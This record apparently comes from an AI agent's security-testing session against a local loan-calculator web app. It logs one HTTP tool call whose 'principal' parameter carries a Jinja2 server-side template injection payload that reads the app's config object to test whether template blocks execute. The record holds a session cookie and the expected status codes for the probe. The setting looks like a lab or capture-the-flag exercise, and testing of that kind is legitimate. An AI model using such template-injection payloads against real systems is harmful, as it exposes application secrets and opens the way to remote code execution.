# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; 200 with False or True means with block works (False=DEBUG is False); 400 means with renders but output non-numeric; 500 means with syntax error or unsupported","directly_call_identifier":"with_block_availability_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","keyword":"loan_principal","method":"GET","query-params":"principal={%with x=config%}{%print('%(DEBUG)s' % x ~ '')%}{%endwith%}\u0026payment=212.47\u0026term=60","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"}}
```

